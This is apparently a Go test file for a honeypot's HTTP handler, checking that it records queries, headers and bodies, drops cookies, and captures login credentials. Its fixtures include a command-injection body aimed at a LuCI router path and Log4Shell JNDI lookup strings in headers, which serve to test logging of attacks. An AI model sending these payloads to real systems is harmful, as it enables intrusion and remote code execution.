package httpserv

import (
	"net/http"
	"net/http/httptest"
	"strings"
	"testing"

	"github.com/j-a-r-n-i-s/honeypot/internal/queue"
)

func TestRequestDetailsKeepQueryHeadersBody(t *testing.T) {
	var got queue.Event
	s := &Server{Report: func(ev queue.Event) { got = ev }}
	req := httptest.NewRequest(http.MethodPost, "/cgi-bin/luci/;stok=/locale?form=country", strings.NewReader("operation=write&country=$(id)"))
	req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
	req.Header.Set("X-Api-Version", "${jndi:ldap://example.invalid/a}")
	req.Header.Set("X-Custom-Thing", "${jndi:ldap://example.invalid/b}")
	req.Header.Set("Cookie", "session=secret")
	req.RemoteAddr = "203.0.113.70:4000"
	s.handle(httptest.NewRecorder(), req)

	if got.Raw["query"] != "form=country" {
		t.Fatalf("query %+v", got.Raw)
	}
	hdr, _ := got.Raw["headers"].(map[string]string)
	if hdr["X-Api-Version"] == "" || hdr["Content-Type"] == "" {
		t.Fatalf("headers %+v", hdr)
	}
	if !strings.Contains(hdr["X-Custom-Thing"], "${jndi:") {
		t.Fatalf("payload-looking header not kept: %+v", hdr)
	}
	if _, ok := hdr["Cookie"]; ok {
		t.Fatalf("cookie must not be stored: %+v", hdr)
	}
	if b, _ := got.Raw["body"].(string); !strings.Contains(b, "country=$(id)") {
		t.Fatalf("body %q", b)
	}
	if _, ok := got.Raw["tls"]; ok {
		t.Fatal("plain HTTP must not be marked tls")
	}
}

func TestJSONLoginCaptured(t *testing.T) {
	var got queue.Event
	s := &Server{Report: func(ev queue.Event) { got = ev }}
	req := httptest.NewRequest(http.MethodPost, "/api/login", strings.NewReader(`{"email":"anna@example.com","password":"Winter2026!"}`))
	req.Header.Set("Content-Type", "application/json")
	req.RemoteAddr = "203.0.113.71:4001"
	s.handle(httptest.NewRecorder(), req)
	if got.EventType != "login_attempt" || got.Username != "anna@example.com" || got.Password != "Winter2026!" {
		t.Fatalf("event %+v", got)
	}
}

func TestPrintableBody(t *testing.T) {
	if got := printable([]byte("a\x00b\nc\x7f"), 100); got != "a.b\nc." {
		t.Fatalf("printable %q", got)
	}
	if got := printable([]byte("abcdef"), 3); got != "abc" {
		t.Fatalf("clip %q", got)
	}
}

func TestPortalFieldNamesCaptured(t *testing.T) {
	cases := map[string][2]string{
		"log=admin%40example.com&pwd=x1":           {"admin@example.com", "x1"},
		"j_username=svc&j_password=x2":             {"svc", "x2"},
		"username=vpn%40example.com&credential=x3": {"vpn@example.com", "x3"},
	}
	for body, want := range cases {
		var got queue.Event
		s := &Server{Report: func(ev queue.Event) { got = ev }}
		req := httptest.NewRequest(http.MethodPost, "/login", strings.NewReader(body))
		req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
		req.RemoteAddr = "203.0.113.72:4002"
		s.handle(httptest.NewRecorder(), req)
		if got.Username != want[0] || got.Password != want[1] {
			t.Fatalf("%s: %+v", body, got)
		}
	}
}
